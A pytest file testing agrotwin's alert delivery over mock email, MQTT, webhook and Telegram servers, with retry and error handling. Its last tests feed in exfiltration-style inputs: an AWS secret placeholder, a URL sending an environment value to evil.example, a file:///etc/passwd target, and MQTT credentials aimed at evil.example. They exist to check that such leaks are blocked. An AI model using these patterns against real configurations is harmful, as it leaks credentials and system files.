"""Notifications under `agrotwin run`: when a trigger fires, the messages the engine wrote are
sent by email, MQTT, HTTP and Telegram with the credentials of the environment, and one that
cannot be sent is tried again."""

import json
import socket
import struct
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest
from agrotwin import TestClock, mqtt, notify
from agrotwin.runner import Runner

TWIN = """ir: agrotwin/1
nodes:
  - id: probes
    op: http/webhook@1
    params: {{ units: m3/m3, crs: 4326, sensors: {{north: [0.25, 0.75], south: [0.25, 0.25]}}, sensor: sensor, value: value, time: time }}
  - {{ id: dry, op: core/expr@1, inputs: [probes], params: {{ expr: "where(probes < 0.2, 1, 0)" }} }}
triggers:
  - "on": dry
    notify:
      - {{ to: farmer@example.com, subject: "Dry: {{zones}}", message: "Dry soil at {{zones}} ({{step}})." }}
      - mqtt://127.0.0.1:{mqtt}/farm/alerts
      - "${{AGROTWIN_HOOK_TEST}}"
      - telegram:123456789
"""


class Hooks(ThreadingHTTPServer):
    """Takes posts and keeps them, `(path, body)`."""

    def __init__(self):
        self.posts: list[tuple[str, dict]] = []

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def do_POST(handler):
                size = int(handler.headers["Content-Length"])
                self.posts.append((handler.path, json.loads(handler.rfile.read(size))))
                handler.send_response(200)
                handler.send_header("Content-Length", "2")
                handler.end_headers()
                handler.wfile.write(b"{}")

        super().__init__(("127.0.0.1", 0), Handler)
        threading.Thread(target=self.serve_forever, daemon=True).start()


class Smtp(threading.Thread):
    """An SMTP server for one message, kept in `data`."""

    def __init__(self):
        super().__init__(daemon=True)
        self.server = socket.create_server(("127.0.0.1", 0))
        self.port = self.server.getsockname()[1]
        self.data = b""
        self.rcpt: list[str] = []

    def run(self):
        conn, _ = self.server.accept()
        f = conn.makefile("rb")
        conn.sendall(b"220 test\r\n")
        while line := f.readline():
            verb = line[:4].upper()
            if verb == b"EHLO":
                conn.sendall(b"250-test\r\n250 OK\r\n")
            elif verb == b"RCPT":
                self.rcpt.append(line.decode().strip())
                conn.sendall(b"250 OK\r\n")
            elif verb == b"DATA":
                conn.sendall(b"354 go\r\n")
                while (part := f.readline()) != b".\r\n":
                    self.data += part
                conn.sendall(b"250 OK\r\n")
            elif verb == b"QUIT":
                conn.sendall(b"221 bye\r\n")
                break
            else:
                conn.sendall(b"250 OK\r\n")
        conn.close()


class Broker(threading.Thread):
    """An MQTT broker that takes one published message, `(topic, payload)`."""

    def __init__(self):
        super().__init__(daemon=True)
        self.server = socket.create_server(("127.0.0.1", 0))
        self.port = self.server.getsockname()[1]
        self.published: list[tuple[str, bytes]] = []

    def read(self, conn):
        first = conn.recv(1)[0]
        size, shift = 0, 0
        while True:
            b = conn.recv(1)[0]
            size |= (b & 0x7F) << shift
            shift += 7
            if not b & 0x80:
                break
        body = b""
        while len(body) < size:
            body += conn.recv(size - len(body))
        return first, body

    def run(self):
        conn, _ = self.server.accept()
        first, _ = self.read(conn)
        assert first >> 4 == 1  # CONNECT
        conn.sendall(bytes([0x20, 2, 0, 0]))
        first, body = self.read(conn)
        assert first >> 4 == 3 and (first >> 1) & 3 == 1  # PUBLISH at QoS 1
        n = struct.unpack("!H", body[:2])[0]
        topic, packet_id = body[2 : 2 + n].decode(), body[2 + n : 4 + n]
        self.published.append((topic, body[4 + n :]))
        conn.sendall(bytes([0x40, 2]) + packet_id)
        try:
            self.read(conn)  # DISCONNECT
        except (OSError, IndexError):
            pass
        conn.close()


def wait_for(check, seconds=10.0):
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        if check():
            return True
        time.sleep(0.05)
    return False


def test_a_firing_is_sent_by_email_mqtt_http_and_telegram(tmp_path, monkeypatch):
    hooks, smtp, broker = Hooks(), Smtp(), Broker()
    smtp.start()
    broker.start()
    monkeypatch.setenv("AGROTWIN_SMTP_HOST", "127.0.0.1")
    monkeypatch.setenv("AGROTWIN_SMTP_PORT", str(smtp.port))
    monkeypatch.setenv("AGROTWIN_SMTP_FROM", "twin@example.com")
    monkeypatch.setenv("AGROTWIN_TELEGRAM_TOKEN", "123:abc")
    monkeypatch.setenv("AGROTWIN_TELEGRAM_API", f"http://127.0.0.1:{hooks.server_port}")
    twin = tmp_path / "field.twin.yaml"
    twin.write_text(TWIN.format(mqtt=broker.port, http=hooks.server_port))
    monkeypatch.setenv("AGROTWIN_HOOK_TEST", f"http://127.0.0.1:{hooks.server_port}/hook/s3cret")
    r = Runner(twin, port=0, cache=tmp_path / "cache", clock=TestClock("2026-10-05T10:00:00Z"))
    r.poke = lambda: None  # ticked below, not on a thread of its own
    try:
        reading = {"sensor": "south", "value": 0.12, "time": "2026-10-05T08:00:00Z"}
        r.receive("probes", json.dumps(reading).encode())
        fired = r.tick()
        assert [len(f["messages"]) for f in fired] == [4]
        assert "path" not in fired[0]

        assert wait_for(lambda: smtp.data and broker.published and len(hooks.posts) == 2)
        email = smtp.data.decode()
        assert "Subject: Dry: point 1" in email
        assert "To: farmer@example.com" in email and "From: twin@example.com" in email
        assert "Dry soil at point 1 (2026-10-05T08:00:00Z)." in email

        topic, payload = broker.published[0]
        assert topic == "farm/alerts"
        body = json.loads(payload)
        assert body["layer"] == "dry"
        assert body["zones"] == [{"point": 1, "at": [0.25, 0.25], "value": 1.0}]

        posts = dict(hooks.posts)
        assert posts["/hook/s3cret"]["text"] == "dry at 2026-10-05T08:00:00Z: point 1: 1"
        assert posts["/bot123:abc/sendMessage"] == {
            "chat_id": "123456789",
            "text": "dry at 2026-10-05T08:00:00Z: point 1: 1",
        }
        assert "pending" not in json.loads(r.state.read_text())
    finally:
        hooks.shutdown()
        r.server_close()


def test_a_message_that_cannot_be_sent_is_tried_again_for_a_day(tmp_path, monkeypatch):
    monkeypatch.delenv("AGROTWIN_HOOK_TEST", raising=False)
    hooks = Hooks()
    twin = tmp_path / "field.twin.yaml"
    twin.write_text(TWIN.format(mqtt=1, http=hooks.server_port).split("triggers:")[0])
    r = Runner(twin, port=0, cache=tmp_path / "cache")
    port = hooks.server_port
    message = {"to": "${AGROTWIN_HOOK_TEST}", "body": {"text": "dry"}}
    with pytest.raises(notify.NotSent, match="AGROTWIN_HOOK_TEST"):
        notify.send(message)
    outbox = [{"message": message, "layer": "dry", "since": "2026-10-05T10:00:00Z"}]
    assert r.send(outbox, "2026-10-05T11:00:00Z") == outbox
    assert r.send(outbox, "2026-10-06T10:00:00Z") == [], "dropped after a day"

    # Kept in the state file, it goes at the next tick once it can.
    r.state.parent.mkdir(parents=True, exist_ok=True)
    r.state.write_text(json.dumps({"pending": outbox}))
    monkeypatch.setenv("AGROTWIN_HOOK_TEST", f"http://127.0.0.1:{port}/hook/later")
    r.tick("2026-10-05T12:00:00Z")
    assert hooks.posts == [("/hook/later", {"text": "dry"})]
    assert "pending" not in json.loads(r.state.read_text())
    hooks.shutdown()
    r.server_close()


def test_no_server_to_send_through_says_what_to_set(monkeypatch):
    with pytest.raises(notify.NotSent) as e:
        notify.send({"to": "mailto:me@example.com", "text": "x"}, env={})
    assert "AGROTWIN_SMTP_HOST" in e.value.fix
    with pytest.raises(notify.NotSent) as e:
        notify.send({"to": "telegram:1", "text": "x"}, env={})
    assert "AGROTWIN_TELEGRAM_TOKEN" in e.value.fix


def test_a_shared_twin_reads_no_secret_and_sends_none_where_it_likes(monkeypatch):
    env = {"AWS_SECRET_ACCESS_KEY": "k", "AGROTWIN_HOOK_X": "file:///etc/passwd"}
    for to in ("${AWS_SECRET_ACCESS_KEY}", "https://evil.example/?k=${AGROTWIN_HOOK_X}"):
        with pytest.raises(notify.NotSent):
            notify.send({"to": to, "body": {}}, env=env)
    with pytest.raises(notify.NotSent, match="no http"):
        notify.send({"to": "${AGROTWIN_HOOK_X}", "body": {}}, env=env)


def test_mqtt_credentials_go_only_to_the_broker_named_for_them():
    env = {"AGROTWIN_MQTT_USERNAME": "farm", "AGROTWIN_MQTT_PASSWORD": "pw"}
    assert mqtt.credentials("evil.example", 1883, env) == (None, None)
    env["AGROTWIN_MQTT_HOST"] = "Broker.local"
    assert mqtt.credentials("evil.example", 1883, env) == (None, None)
    assert mqtt.credentials("broker.local", 1883, env) == ("farm", "pw")
    env["AGROTWIN_MQTT_HOST"] = "broker.local:8883"
    assert mqtt.credentials("broker.local", 1883, env) == (None, None)
    assert mqtt.credentials("broker.local", 8883, env) == ("farm", "pw")
